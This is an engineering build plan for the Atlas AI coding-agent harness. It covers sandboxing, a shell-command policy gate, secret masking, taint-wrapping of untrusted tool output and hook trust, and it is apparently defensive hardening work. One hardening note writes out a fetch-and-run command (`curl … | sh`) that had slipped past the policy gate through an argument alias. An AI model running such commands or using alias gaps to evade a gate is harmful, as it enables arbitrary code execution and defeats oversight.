# Atlas Harness Engineering Upgrade Build Plan

> **Partly history (2026-12-03).** The inner engine, ACP, sandbox and chat ergonomics described here are still in use (`src/atlas/engine/`, `src/atlas/tui/`); the parts about `atlas run/build`, the workflow UI and pipeline roles describe code that was removed.
>
> **Consolidated (2026-12-07):** Waves 0–4 are kept here as the implementation record (linked from [ADR 0002](decisions/0002-harness-engineering-upgrades.md)). All remaining live backlog items — paused C4 skills metadata, unclosed ADR 0002 A6 parallel read batching in chat drivers, and selective Wave 5 items (`mcp_config.json` MCP client, `atlas acp` server, optional persistent shell/tmux) — have been extracted into the canonical roadmap at [docs/HARNESS_FULL_POWER_PLAN.md](HARNESS_FULL_POWER_PLAN.md).

> **Status:** Signed off with the six recommended defaults (§6) · Waves 0–4 done & verified on macOS (skills parts paused), Wave 5 deferred · see Implementation status · 2026-12-02
> **Governing ADR:** [`docs/decisions/0002-harness-engineering-upgrades.md`](decisions/0002-harness-engineering-upgrades.md) (33 items: `A1–A11`, `B1–B9`, `C1–C9`, `D1–D4`)
> **Related Plans:** [`docs/decisions/0001-phase1-plain-python.md`](decisions/0001-phase1-plain-python.md) · [`docs/SUPERPOWERS_ALIGNMENT_PLAN.md`](SUPERPOWERS_ALIGNMENT_PLAN.md) · [`docs/INTERACTIVE_CLI_PLAN.md`](INTERACTIVE_CLI_PLAN.md) · [`ARCHITECTURE.md`](../ARCHITECTURE.md)
> **Purpose:** Implementation-ready, reviewable, and agent-executable build plan with strict disjoint file ownership per parallel wave, exact Python/Pydantic interfaces, verification gates, and zero framework bloat.

---

## Implementation status (updated 2026-12-02)

The owner said "implement" with no changes to §6, so the six recommended defaults apply. The owner also paused all skills work (superpowers Phase 2), so the skill parts of C4 wait with it.

| Wave | Status | Notes |
| :--- | :--- | :--- |
| 0 — Security, metrics, doctor, agy flags | **Done** | WP-0A–0D. Offline suite green; ruff and mypy clean. |
| 1 — Engine core | **Done** | WP-1A–1D. `src/atlas/engine/` (capabilities, prompts, edit, truncate, tools, secrets, middleware, transport, loop). `run_openai_tool_loop` is now a facade over `LoopEngine` with the same signature; both chat drivers run on the engine. |
| 2 — Persistence, context, safety, repo map | **Done**, except the skills parts | WP-2A–2E. Paused with the skills work (owner, 2026-11-30): the C4 parts of WP-2D (`SkillMetadata.paths`/`requires`, `.agents/{skills,plugins}.json` and `plugin.json` discovery, `scripts/`/`references/` listing) and `PathTriggerMatcher`. Verified live on macOS with `ATLAS_SEATBELT_CONTRACT=1` (`/usr/bin/sandbox-exec`). |
| 3 — ACP, orchestrator, delegation, goal | **Done** | WP-3A–3D. Verified live on macOS: `atlas doctor --conformance` passed **10/10 probes** (`antigravity` 5/5, `claude_code` 5/5). |
| 4 — Artifacts, lessons, slash commands | **Done** | WP-4A–4D. Covered by offline integration tests plus Tier 1 TUI upgrades (`docs/TUI_TIER1_DESIGN.md`). |
| 5 — P2 extensibility | **Deferred** (§6 decision 6) | |

Rulings made while building (deviations from the text below):

- **WP-0A:** `BaseHTTPRequestHandler` rewrites a leading `//` in the request target to `/` before setting `self.path`. Both servers therefore check the raw request line (`net_guard.raw_request_target`), so a protocol-relative target still gets a 403.
- **WP-0B:** `TestLLM` sets `__test__ = False` so pytest does not try to collect it.
- **WP-0C:**
  - `config/models.yaml` and the README also moved to `gemini-embedding-2`.
  - Qdrant collections indexed with the preview model may need a re-index if search quality drops.
  - `atlas doctor` also lists every credential variable set in the shell, masked (`whoami`).
- **WP-0D:**
  - `--effort`, `--add-dir`, `--settings` and `stream-json` are passed only when the installed `agy --help` lists them. Help is probed once per binary, and only when one of these options is set, so an older `agy` never fails on an unknown flag.
  - `stream-json` in `run_chat_turn` is opt-in (`stream_json=True`). Atlas has not yet seen real `agy` stream output; the opt-in live test `ATLAS_AGY_CONTRACT=1 pytest -k real_agy_help` checks that the flags exist.
- **Engine data (Wave 1):** `StrictModel` strips leading and trailing whitespace from every string. Engine models therefore use `engine.base.EngineModel`, which forbids unknown fields like `StrictModel` but keeps file contents, tool output and model text byte-exact.
- **WP-1A:** `resolve_model_capabilities` treats LM Studio's `google/gemma-…` ids as local. Local servers keep receiving `max_completion_tokens`, as before; cloud models get whichever key they accept.
- **WP-1B:**
  - The edit cascade has four stages: exact, trailing whitespace, indentation, and whitespace collapsed. Each stage must find exactly one match.
  - `edit_file` now refuses an ambiguous `old_text` (it used to edit the first match). Its tool description says so.
  - Taint wrapping is **not** applied to workspace file tools (`list_files`, `read_file`, `write_file`, `edit_file`). The model must see a file's exact bytes to edit it, and defanging `<`/`>` would make it copy `‹`/`›` into code.
  - `run_command` output, knowledge results and unknown tools are wrapped and defanged.
  - `ToolSpec.max_output_chars` lets `read_file` keep its own 28k pagination instead of the 12k clip.
- **WP-1C:** `events.redact` consults an active `SecretRegistry` (when one is set), and masks credential query parameters and `user:pass@` in URLs. Event payload keys named like auth headers are masked too.
- **WP-1D:**
  - **Truncation guard:** every tool call in a reply cut off at the token limit is dropped, and the model is asked to re-issue them, fewer per reply.
  - **Local builds:** tool calls run through `ToolRegistry`. The model is offered the same schemas as before, so the prompt prefix is unchanged. Gemma's `file_path`, `old_string` and quoted numbers are repaired, and extra arguments are ignored.
  - **Stuck builds:** a stuck local build loop is handed straight to the offload targets when the builder has `offload` configured; otherwise it ends and the run goes on to verify.
  - **Verify-on-stop:** in chat it is active only when the session can run shell commands and is not read-only. Edits to prose files (`.md`, `.txt`, `.rst`) do not count.
  - **Chat reasoning effort:** now comes from `chat.reasoning_effort`, which defaults to `"none"` as before.
  - **Shared fingerprints:** failure fingerprints moved to `atlas/fingerprints.py`, shared by the fix loop and `StuckDetector`.
- **WP-2A:**
  - `run_plan` and `run_build` always record `runs/<id>/events.jsonl`. If the live UI or the chat build view already attached a persisting bus, it is reused, so nothing is written twice. `ATLAS_EVENTS=0` turns this off.
  - Chat transcripts stamp each record with `event_id`/`parent_id`, and `session.json` keeps `leaf_event_id`.
  - `SessionStore.trajectory()` holds the full engine DAG.
  - `/history off` still writes nothing.
- **WP-2B:**
  - `/compact` cuts at a user turn and puts the summary in a user message plus a short assistant reply. There is no more mid-history `system` message, which Gemma templates reject.
  - Chat history holds no tool messages, so `/compact` uses the anchored summary directly.
  - The engine uses `AutoCondenserMiddleware`: it condenses proactively at 70% of the window, and on a context overflow it condenses and retries once.
- **WP-2C:**
  - **Seatbelt:** the profile has not been run on macOS here. On first use Atlas checks that `/usr/bin/true` runs under it, and otherwise falls back to the `PolicyRail` checks with a warning. The opt-in live test is `ATLAS_SEATBELT_CONTRACT=1`.
  - **Hooks:** `~/.atlas/hooks.json` is always loaded. A workspace's `.agents/hooks.json` is loaded only when the workspace is explicitly trusted, so a cloned repo cannot run commands just by being opened.
  - **Chat sandbox:** chat `run_command` is not Seatbelt-wrapped, because chat users install packages and use the network. It gets the `PolicyRail` hard-deny floor and hooks instead. Builds use Seatbelt when `sandbox` and `allow_shell` are both on.
- **WP-2D:**
  - The repo-map cache is written only when a `cache_path` is given, never into the workspace.
  - Rule discovery reads `AGENTS.md` and `GEMINI.md`, not `CLAUDE.md`.
  - The optional repo-map context for `research.py` is not added yet.
- **WP-2E:**
  - New builder flags `repo_map: false` and `sandbox_allow_localhost: false` are in `config/harness.yaml`. The repo map is off by default because a new app has nothing to map yet.
  - Local builds write `runs/<id>/local_turns.jsonl` and publish a `turn` event per model turn (UIs ignore unknown kinds).
  - In builds, policy refusals reach the model as tool errors.
- **WP-3A:**
  - ACP backends use `provider: acp` with either `preset: agy|claude|opencode|codex` or `command: [...]`.
  - Atlas acts as the ACP client. It serves `fs/read_text_file` only inside the working folder and `fs/write_text_file` only for workspace tasks. It answers permission requests with "reject" for read-only roles and offers no terminal.
  - Read-only calls also compare file hashes before and after.
  - API keys are dropped from the agent's environment unless `auth: api`.
  - `atlas validate-config` prints a warning for Gemini 1.x/2.0/2.5 model ids.
  - First-party `anthropic/…` LiteLLM calls get prompt-cache breakpoints. OpenRouter calls do not.
  - `atlas doctor --conformance` runs five live probes per configured harness that names a `model`.
- **WP-3B:**
  - `builder.mode: orchestrator` is opt-in, needs `local_harness: local_openai`, and leaves `whole` as the default.
  - The planner is the `planner` role if one is configured, else `judge`.
  - Each step runs `_run_local_build` with `raise_on_stuck`.
  - The planner's verify command runs only when `PolicyRail` rates it low risk, and under Seatbelt when sandboxing is on.
  - A step that still fails after repair raises, so the usual offload targets take over in the same folder and finished steps are kept.
  - There is no separate per-step cloud executor yet: the existing offload is the escalation.
- **WP-3C:**
  - Hand-off and supervisor briefs carry a `FilteredRollout`: intent, files, failing checks and summary, no raw tool output. The supervisor brief keeps its old keys and adds `rollout`.
  - `ask_oracle` is opt-in (`chat.ask_oracle: true`). It is a one-question Sonnet consult on the Claude subscription, at most 2 per turn.
  - `SwitchLLMTool` (`switch_llm`) is opt-in (`chat.switch_llm: true`); it stays off by default so Gemma's tool slots and `/model` between turns stay clean, and confirms via the session before switching `meta.driver`.
- **WP-3D:** the critics and `GoalController` are ready. The `/goal` chat command comes in WP-4D.
- **WP-4A:**
  - The four tools live in `engine/agent_tools.py`. Status spellings are forgiving (`completed` → `done`, `pending` → `todo`, ...); an unknown status is an error listing the allowed ones.
  - `update_focus` keeps the first 8 words instead of rejecting a longer phrase, and accepts 1–2 words.
  - Local models are offered at most 14 tools (`MAX_LOCAL_TOOLS`). `select_agent_tools` adds `update_steps`, `update_focus`, `task_tracker`, `think` in that order until the budget is used up. `think` is never offered to a thinking model.
  - `LLMSummarizingCondenser(task_tracking=...)` appends a `## TASK_TRACKING` block to every summary.
  - `strip_pty_queries` runs on `run_command` output in chat and in builds (`ToolSpec.terminal_output`). Other escapes, including colours, are kept.
  - **Defaults:** chat has `chat.agent_tools: true`. Builds have `agent_tools: false` (opt-in, like `repo_map`) because it adds three tools to Gemma's build prompt; when on, builds get `update_steps`, `update_focus` and `task_tracker`, shown live in the workflow UI.
- **WP-4B:**
  - `.atlas/lessons.json` is `{"version": 1, "files": {path: {content_hash, overview, sections}}}`. The key `"."` holds workspace-wide rules, which never go stale.
  - `.ua/` is design/schema inspiration only and is never read at runtime (neither `repo_map` nor `lessons` reads `.ua/`).
  - Chat artifacts go to `<workspace>/.atlas/artifacts/`. `ArtifactStore.record_approval` writes `<name>.approval.json` with the SHA-256 the human approved.
  - `GET /api/artifacts` and `/api/artifacts/<name>` serve `runs/<id>/artifacts/` as redacted JSON. Nothing in the pipeline writes there yet; the endpoints and the UI panel are ready for it.
- **Post-review hardening (2026-12-01):**
  - Tightened `PolicyRail` quote-aware segmentation, wrapper unwrapping (`env`, `nice`, `timeout`, `stdbuf`), recursive subshell (`sh`/`bash`/`zsh -c|-lc`) inspection, normalized home/relative path checks, and fail-closed shell unparseables; normalized argument aliases inside `GuardedToolExecutor._gate` before hooks/policy.
  - Removed runtime `.ua/` loading from `repo_map` and `lessons`.
  - Added tool-call-group boundary preservation (`safe_batch_boundaries`) and role-alternation safety (`_summary_for_tail`) in the condenser; wired `AutoCondenserMiddleware` into `LocalOpenAIAdapter` and `LocalGemmaDriver`, and kept `## TASK_TRACKING` in `/compact`.
  - Preserved `exit_code` parsing and verify-command tracking across taint-wrapped tool outputs while taint-wrapping handler-returned `"Error: ..."` strings.
  - Fixed `/rewind` to turn 0 (`head_is_empty` persistence), dangling trailing user turn trimming, post-`/compact` `/rewind <n>`, `/goal` pre-dirty edit tracking (`snapshot_file_hashes`) and `last_verify_output`, `/btw`/`/grill-me` routing for `neon*`/`opus` and model capability kwargs, `AskOracleTool` OpenRouter confirmation enforcement, `HookEventType.PRE_COMPACT`, chained hook `overwrite` merging, `SecretRegistry.mask_model` `SkipSecretMasking` preservation and wiring (`LocalOpenAIAdapter`, `AtlasInteractiveSession`), `FileHistoryManager` + `undo_edit` wiring, `ACPAdapter` escape/version checks, and `TrajectoryLog` crash-safe `written_last_id` recovery.
  - Second pass on that review (2026-12-01):
    - The policy gate now folds argument aliases for every model, not just local ones. The chat toolkit renames `cmd` → `command` for cloud models too, so a cloud model's `{"cmd": "curl … | sh"}` used to pass the check and then run. `run_command` with no command is now an error instead of running an empty shell.
    - When the kept tail of a condensed history has no user message (one long tool loop after a single request, as in local builds), the request is kept word for word in the summary under `## CURRENT_REQUEST (verbatim)`. It carries through later condensations and is not re-summarized.
    - A tool that raises gets its error text defanged, so it cannot open or close prompt tags.
    - `/goal` detects changes from file size and modification time, skipping dependency folders, instead of hashing every file in the workspace before and after each step. It gives up above 50,000 files and falls back to the files the chat tools touched.
    - `seatbelt_active(cfg)` runs the Seatbelt smoke check before answering, so a build is never reported as sandboxed while its commands fall back to a plain shell.
- **WP-4C:** aliases are `/undo` → `/rewind` and `/quit` → `/exit`. Argument completion covers `/permissions`, `/model`, `/local`, `/history`, `/handoff`, `/goal` flags, `/rewind` and saved artifact names.
- **WP-4D:**
  - The ten commands live in `tui/ergonomics.py`; `handle_slash` only forwards them. This kept the `tui/app.py` diff small while the TUI presentation work was editing the same file.
  - `/plan` runs its planning turn in `read-only` mode and restores the previous mode afterwards, even if the turn fails.
  - `/goal --check CMD` runs `CMD` through the chat toolkit, so the session's approval mode and the `PolicyRail` floor apply. Harness drivers (Sonnet, Neon) run their own tools; without `--check` they are judged only on "files changed" and "scope".
  - `/rewind` moves the transcript leaf and the engine trajectory follows; nothing is deleted. Files are not reverted.
  - `/btw` and `/grill-me` use a tool-free one-shot: local Gemma when it is the driver and loaded, else Sonnet on the Claude subscription. `/btw` sends the chat's own system prompt and history (so a local prompt cache still matches) and appends nothing.
  - `/context` estimates about 4 characters per token. Project rules are listed as a note, because chat does not load them (builds do).
- **Codex & Tier 1 TUI updates (2026-12-01 / 2026-12-02):**
  - Enforced Seatbelt + read-only rollback inside `ACPAdapter.run_workspace_task`, secret masking on final returned responses + `TrajectoryLog` serialization, non-empty `OrchestratorPlan.steps` validation, opt-in `chat.switch_llm` wiring in `LocalGemmaDriver`, and `/goal --scope` wiring into `ScopeCritic`.
  - Delivered Tier 1 scrollback-native TUI upgrades and §9 review fixes ([`docs/TUI_TIER1_DESIGN.md`](TUI_TIER1_DESIGN.md)) plus `atlas doctor` defaulting to `config/harness.yaml` and printing `Terminal:` diagnostics (`test_cli.py`, `1,090+` passing suite).

---

## 1. Executive Summary, Scope & Hard Constraints

### 1.1 Goal
Upgrade Atlas from a strong outer spec-to-app meta-harness with a hand-rolled inner loop into a hardened, modular, KV-cache-efficient **hybrid coding harness** by unifying `local_openai.py`, `tui/drivers.py`, and `tui/tools.py` onto a plain-Python `src/atlas/engine/` core, closing live loopback security gaps, adding deterministic Seatbelt + `PolicyRail` + `SecretRegistry` safety, building a two-tier `.ua`-compatible zero-RAG `repo_map.py`, hosting external harnesses via `ACPAdapter` (`agy acp` + `claude-agent-acp`), adding Cloud-Planner → Local-Gemma-Executor `TwoPhaseOrchestrator`, and enriching TUI/`atlas ui` ergonomics.

### 1.2 Hard Engineering Constraints (Non-Negotiable)
1. **ADR 0001 Plain Async Python + Pydantic (`StrictModel`):**
   - Zero agentic frameworks (`LangChain`, `LangGraph`, `AutoGen`, `CrewAI`, `ADK`).
   - Zero new heavy runtime dependencies in `pyproject.toml` (keep runtime strictly `httpx`, `litellm`, `prompt_toolkit`, `pydantic`, `pyyaml`, `python-dotenv`, `rich`; Python `>= 3.11`).
   - Zero vector-embedding RAG over code (`knowledge.py` Qdrant stays strictly for personal/wiki knowledge, never source code).
2. **24 GB Apple M5 Pro Local Gemma Guardrails (`config/harness.yaml`):**
   - Strictly `<= 14B` local model (`only_preferred: true`, `max_parameter_size_b: 14`, `memory_budget_fraction: 0.70`, `min_context_tokens: 49152`), exclusive single-server policy (`LM Studio` → `Ollama`, never both; idle TTL `--ttl 1800` / `OLLAMA_KEEP_ALIVE=15m`).
   - **Strictly single-agent locally** — zero parallel local 12B subagents. Multi-agent fan-out (`Dual Supervisor`, `ACPAdapter`, `TwoPhaseOrchestrator` planner, P2 `run_workflow`/swarm) is **cloud-only**.
   - Keep local Gemma tool count compact (`< 15` tools total; currently 4–5 in build, 11 in chat) and preserve bit-exact Turn-0 prompt prefixes for MLX KV-cache reuse.
3. **100% Offline Test Suite (`tests/conftest.py`):**
   - `tests/conftest.py` enforces `LITELLM_MODE=PRODUCTION` and strips all `*_API_KEY`/`*_TOKEN`/`*_SECRET` env vars via an `autouse` fixture.
   - All new tests must run 100% offline/mocked (currently **476 tests** across 36 files). Live binary/API contract tests must be opt-in behind `ATLAS_*_CONTRACT=1`.
4. **Backward Compatibility & Cross-Plan Harmony:**
   - Preserve `run_openai_tool_loop` signature in `src/atlas/harnesses/local_openai.py` as a thin backward-compatible facade (`tests/test_local_openai_adapter.py` and `tests/test_tui_tools_and_gemma.py` test it directly).
   - Preserve `atlas ui` (`src/atlas/ui/static/index.html:571-670`) and TUI build progress (`src/atlas/tui/renderer.py:127-160`) SSE compatibility — both cleanly ignore unknown `ev.kind` values.
   - **Harmony with `SUPERPOWERS_ALIGNMENT_PLAN.md` (locked 2026-11-30):**
     - `A5` (`StuckDetector`) shares normalized failure fingerprints with Superpowers §3.6.
     - `A7` (`VerifyOnStopMiddleware`) implements Superpowers P9 in TUI chat.
     - `B4` (`rules.py` `AGENTS.md` discovery) aligns with Superpowers §3.10.
     - `C4` (`skills.py` metadata/discovery + `PathTrigger`) complements Superpowers §5.2 (`SkillContextRouter` + `src/atlas/core_skills/` + `max_active_skills: 2`, `<= 2,000` tokens) without duplicating turn-level skill routing.
     - `C5` (`TwoPhaseOrchestrator`) and Superpowers §3.3–3.4 (`builder.mode: tasks`) are both opt-in alongside default `whole` (`build_app_workspace`).
     - `C8` (`AntigravityCLIAdapter` flags in WP-0D) provides the clean flag seam for Superpowers §3.12 headless plugin-isolation flags (`--settings`).
     - `D3` (`/plan` artifact feedback gate) harmonizes with Superpowers §3.2 (`DESIGN.md` + `atlas approve`).
   - **Harmony with `INTERACTIVE_CLI_PLAN.md`:**
     - Preserves all existing slash commands (`/build`, `/spec`, `/model`, `/supervise`, `/handoff`, `/permissions`, `/local`, `/tokens`, `/compact`, `/clear`, `/resume`, `/history off`, `/exit`), `~/.atlas/sessions/<uuid>/` (`0700`/`0600`), `/history off` zero-write invariant, and `usage/ledger.jsonl` (`mode: chat`).

---

## 2. Target Architecture & Module Map

```text
┌──────────────────────────────────────────────────────────────────────────────┐
│                         OUTER META-HARNESS & SURFACES                        │
│  atlas cli (cli.py) │ runner.py (unconditional RunEventBus -> events.jsonl)  │
│  tui/app.py + slash.py + renderer.py │ ui/server.py (+ net_guard.py D1)      │
│  pipeline/{research,build,verify}.py │ artifacts.py (D3) │ lessons.py (B9)   │
└──────────────┬───────────────────────────────────────┬───────────────────────┘
               │                                       │
               ▼                                       ▼
┌─────────────────────────────────────────┐ ┌──────────────────────────────────┐
│     EXTERNAL HARNESSES (harnesses/)     │ │   REPO ORIENTATION & SKILLS      │
│ • claude_code.py (+ auth_source)        │ │ • repo_map.py (.ua/ + AST ->     │
│ • antigravity.py (+ --effort,           │ │   <=2.5k Turn-0 digest +         │
│   stream-json, net_guard proxy D1)      │ │   lazy lookup_repo_map) (B4)     │
│ • acp.py + acp_contracts.py             │ │ • rules.py (24KB AGENTS.md       │
│   (agy acp, claude-agent-acp) (C1)      │ │   budget + PathTrigger) (B4/C4)  │
│ • conformance.py (doctor --conformance) │ │ • skills.py (paths:/requires:/   │
│ • local_openai.py (THIN FACADE)         │ │   plugin.json/scripts/) (C4)     │
└──────────────┬──────────────────────────┘ └──────────────────┬───────────────┘
               │                                               │
               ▼                                               ▼
┌──────────────────────────────────────────────────────────────────────────────┐
│                   UNIFIED INNER ENGINE  (src/atlas/engine/)                  │
│                                                                              │
│  loop.py ─────── LoopEngine / HarnessSession (async turn driver)             │
│    ├── transport.py    ModelTransport (OpenAICompat + LiteLLM + TestLLM)     │
│    ├── capabilities.py ModelCapabilities, LONG_PROMPT_PATTERNS, Ollama errs  │
│    ├── prompts.py      PromptRegistry (CacheTier.STATIC|DYNAMIC) + JSON norm │
│    ├── tools.py        ToolRegistry, ToolAnnotations, ResourceLockManager,   │
│    │                   arg coercion + local aliases + DSML fallback          │
│    ├── edit.py         4-stage unique edit cascade, atomic_write, undo_edit  │
│    ├── truncate.py     maybe_truncate (head+tail SHA-256 offload) + taint    │
│    ├── escape_filter.py PTY DSR sequence stripper (A11)                      │
│    ├── agent_tools.py  TaskTrackerTool, ThinkTool, UpdateSteps/UpdateFocus   │
│    ├── middleware.py   TurnLimit, StuckDetector, TruncationGuard, VerifyStop │
│    ├── trajectory.py   Branching DAG TrajectoryLog + ExecutionStatus FSM     │
│    ├── view.py         4 ContextView invariants (ManipulationIndices)        │
│    ├── condenser.py    PipelineCondenser (Mask -> Summarize) + hard reset    │
│    ├── policy.py       PolicyRail AST, EnsembleSecurity, ConfirmationPolicy  │
│    ├── sandbox.py      macOS Seatbelt /usr/bin/sandbox-exec builder          │
│    ├── hooks.py        6-event HookDispatcher (agy/OpenHands JSON-stdin)     │
│    ├── secrets.py      SecretRegistry, StreamOutputMask, TTLStateMap         │
│    ├── metrics.py      TokenUsage (cache_read/write), latency, budget cap    │
│    ├── orchestrator.py TwoPhaseOrchestrator (Cloud Planner -> Gemma Exec)    │
│    ├── delegation.py   SubAgentScope, rollout filter, ask_oracle, switch_llm │
│    └── critics.py + goal.py  CriticBase (EmptyPatch/AgentFinished) + /goal   │
└──────────────────────────────────────────────────────────────────────────────┘
               ▲
               │ thin adapters (zero duplicated loop/edit/coercion logic)
┌──────────────┴───────────────────────────────────────────────────────────────┐
│  harnesses/local_openai.py │ tui/drivers.py (Gemma + OpenRouter) │ tui/tools │
└──────────────────────────────────────────────────────────────────────────────┘
```

### Thin Adapter Responsibilities (Existing Modules Kept Backward-Compatible)
- **`src/atlas/harnesses/local_openai.py`:** Preserves `run_openai_tool_loop(...)` public signature as a thin facade configuring `LoopEngine`, `OpenAICompatTransport`, and `ToolRegistry`; wires `LocalOpenAIAdapter.run_workspace_task` with real Seatbelt `sandbox`, Turn-0 `repo_map` digest, and `runs/<run-id>/local_turns.jsonl`.
- **`src/atlas/tui/drivers.py`:** `LocalGemmaDriver` and `OpenRouterChatDriver` both delegate to `LoopEngine` (eliminating the duplicated inline LiteLLM loop at lines 690–741), using `filter_rollout_for_escalation` in `_build_handoff_prompt` (lines 63–88).
- **`src/atlas/tui/tools.py`:** `WorkspaceToolkit` delegates `edit_file`, arg coercion, middle truncation, taint wrapping, and Seatbelt shell execution to `engine/{edit,tools,truncate,sandbox}.py` while keeping TUI diff preview and `files_touched`/`mutated_since_last_verify` tracking.
- **`src/atlas/ui/server.py` & `src/atlas/harnesses/antigravity.py`:** Both call shared `src/atlas/net_guard.py` for loopback security (D1).
- **`src/atlas/knowledge.py`:** Updates default embedding model to GA `gemini-embedding-2` and shares untrusted taint wrapping logic with `engine/truncate.py`.

---

## 3. Complete Traceability Matrix (ADR 0002 → Build Plan)

Every single one of the **33 ADR 0002 items** (`A1–A11`, `B1–B9`, `C1–C9`, `D1–D4`) is mapped below with zero dropped items:

| ADR ID | Upgrade Summary | Priority | Wave | Work Package(s) |
| :--- | :--- | :---: | :---: | :--- |
| **A1** | Unique-Match Guard + 4-Stage Fuzzy Edit Cascade + Atomic Writes + `FileHistoryManager` `undo_edit` | **P0** | Wave 1 | `WP-1B`, wired in `WP-1D` |
| **A2** | Truncation-Poisoning Guard (`finish_reason == "length"`) | **P0** | Wave 1 | `WP-1D` |
| **A3** | Argument Schema Coercion + Local-Only Key Aliases + JSON Schema Hygiene + DSML Fallback | **P0** | Wave 1 | `WP-1B`, wired in `WP-1D` |
| **A4** | Prefix Normalization (`tool_calls` canonical JSON) + `PromptRegistry` (`STATIC\|DYNAMIC`) + Anthropic `cache_control` | **P0** / P1 | Wave 1 / 3 | `WP-1A`, wired `WP-1D` (Anthropic cloud `WP-3A`) |
| **A5** | Composable `TurnMiddleware` + 5-Scenario `StuckDetector` (2-stage nudge-once, `mark_resumed()`, 20-event window) | **P0** | Wave 1 | `WP-1D` |
| **A6** | Concurrency-Safe Parallel Read Batching + `ToolAnnotations` + `ResourceLockManager` | **P0** / P1 | Wave 1 | `WP-1B`, `WP-1D` |
| **A7** | Verify-on-Stop Guard (`mutated_since_last_verify`) | **P0** | Wave 1 | `WP-1D` |
| **A8** | `ModelCapabilities`/`ModelFeatures`, `LONG_PROMPT_PATTERNS` Classifier, `max_completion_tokens`/`reasoning_content`, Ollama Errors *(P2: non-native FC)* | **P0** *(P2)* | Wave 1 *(5)* | `WP-1A`, `WP-1D` *(P2: `WP-5C`)* |
| **A9** | Middle-Clipped Tool Truncation + SHA-256 Deduplicated Artifact Offloading (`maybe_truncate`) | **P0** | Wave 1 | `WP-1B`, wired in `WP-1D` |
| **A10** | `TestLLM` Scripted Replay Fixture + KV-Cache Hit `Metrics` + `max_budget_per_run` | **P0** / P1 | Wave 0 / 1 | `WP-0B` (`max_budget_per_run` enforced in `WP-1D`) |
| **A11** | `TaskTrackerTool` + `ThinkTool` + PTY `escape_filter` + Exponential Retry/Schema Validation *(P2: persistent shell/tmux)* | **P1** *(P2)* | Wave 1 / 4 *(5)* | `WP-1D` (retry/schema), `WP-4A`/`WP-4D` (tools/PTY) *(P2: `WP-5C`)* |
| **B1** | Dual-Tier Persistence: Unconditional `RunEventBus` + Branching DAG `TrajectoryLog` (`parent_id`/`leaf_event_id`) + Checked `ExecutionStatus` | **P0** | Wave 2 | `WP-2A`, wired in `WP-2E` |
| **B2** | 4 Context `View` Atomicity Invariants + `PipelineCondenser` (Mask → Summarize) + `hard_context_reset` | **P0** | Wave 2 | `WP-2B`, wired in `WP-2E` |
| **B3** | Real macOS Seatbelt Sandbox (Permission-Derived Mounts) + `PolicyRail` AST + `EnsembleSecurityAnalyzer` *(P2: `LLMSecurityAnalyzer`)* | **P0** *(P2)* | Wave 2 *(5)* | `WP-2C`, wired in `WP-2E` *(P2: `WP-5C`)* |
| **B4** | Zero-RAG Repo Orientation: Two-Tier `.ua`-Compatible `repo_map.py` (`<=2.5k` Turn-0 Digest + `lookup_repo_map`) + 24 KB/Budget `AGENTS.md` | **P0** | Wave 2 | `WP-2D`, wired in `WP-2E` |
| **B5** | Untrusted-Content Taint Delimiting (Unifying `knowledge.py:624-629` Across All Tool Outputs) | **P0** | Wave 1 | `WP-1B`, wired in `WP-1D` |
| **B6** | Canonical 6-Event Hook Lifecycle (`hooks.json` JSON-stdin Contract) | **P1** | Wave 2 | `WP-2C`, wired in `WP-2E` |
| **B7** | `SecretRegistry` + `StreamOutputMask` + Recursive Model Masking + Header/Query Log Redaction + Stdout Purity | **P0** | Wave 1 | `WP-1C`, wired in `WP-1D` |
| **B8** | `ConfirmationPolicy` Presets (`AlwaysConfirm`/`NeverConfirm`/`ConfirmRisky` + `agy` Presets) & Per-Request Stream Isolation / TTL Reaper | **P0** / P1 | Wave 1 / 2 | `WP-1C`/`WP-1D` (stream/TTL), `WP-2C`/`WP-2E` (confirmation) |
| **B9** | Persistent `code-lessons` Learning Store (`/learn` + Post-Fix Capture with `contentHash` Invalidation) | **P1** | Wave 4 | `WP-4B`, wired in `WP-4D` |
| **C1** | Unified `ACPAdapter` (`acp_contracts.py`; `agy acp` + `claude-agent-acp` Primary) *(P2: `atlas acp` server)* | **P0** *(P2)* | Wave 3 *(5)* | `WP-3A` *(P2: `WP-5B`)* |
| **C2** | Adapter Conformance Bench (`atlas doctor --conformance`) | **P1** | Wave 3 | `WP-3A` |
| **C3** | Selective Rollout Filtering & `SubAgentScope` Toolset Intersection (Single-Agent Local 12B) | **P1** | Wave 3 | `WP-3C` |
| **C4** | File-Touch `PathTrigger` Injection + `paths:`/`requires:` + `.agents/{skills,plugins}.json` & `plugin.json` Discovery + `scripts/`/`references/` *(P2: evals)* | **P0** / P1 *(P2)* | Wave 2 *(5)* | `WP-2D`, wired in `WP-2E` *(P2: `WP-5C`)* |
| **C5** | Two-Phase `Orchestrator` Mode (Cloud Planner → Local Gemma Executor with Repair Handback) | **P0** | Wave 3 | `WP-3B` |
| **C6** | Stateless Single-Turn Cloud Consult (`ask_oracle`) & Mid-Run Profile Switching (`switch_llm`) | **P1** | Wave 3 | `WP-3C` |
| **C7** | Transport-Agnostic `/goal` `GoalController` + `CriticBase` (`EmptyPatchCritic`/`AgentFinishedCritic`) *(P2: `gemini-decision-1`)* | **P1** *(P2)* | Wave 3 *(5)* | `WP-3D`, TUI wired `WP-4D` *(P2: `WP-5C`)* |
| **C8** | `AntigravityCLIAdapter` (`--effort`, `stream-json`, `--add-dir`), GA `gemini-embedding-2` Default & `doctor` Auth-Source Transparency (`whoami`) | **P0** / P1 | Wave 0 / 3 | `WP-0C`, `WP-0D`, `WP-3A` |
| **C9** | Cloud-Only `run_workflow` Dynamic Python Workflows, MCP Client (Stdio + Streamable HTTP), Optional Cloud Swarm & `/schedule` | **P2** | Wave 5 | `WP-5A`, `WP-5B` |
| **D1** | Loopback DNS-Rebinding, Duplicate-Header, Request-Target & Body-Cap Guard (`ui/server.py` + `antigravity.py:_local_openai_proxy`) | **P0** | Wave 0 | `WP-0A` |
| **D2** | Future Voice / Gemma 3 & Gemini Live `NON_BLOCKING` Streaming Hook (`interaction_status` + Interrupts) | **P2** | Wave 5 | `WP-5C` (builds on Wave 1–2 substrate) |
| **D3** | User-Facing Reviewable Artifacts + `/plan` Feedback Gates + Live `update_steps` / `update_focus` Across TUI & `atlas ui` | **P1** | Wave 4 | `WP-4A`, `WP-4B`, wired in `WP-4D` |
| **D4** | High-Leverage TUI Slash Commands (`/context`, `/rewind`, `/fork`, `/grill-me`, `/goal`, `/learn`, `/btw`, `/diff`) | **P1** | Wave 4 | `WP-4C`, wired in `WP-4D` |

---

## 4. Phased Build Waves & Self-Contained Work Packages

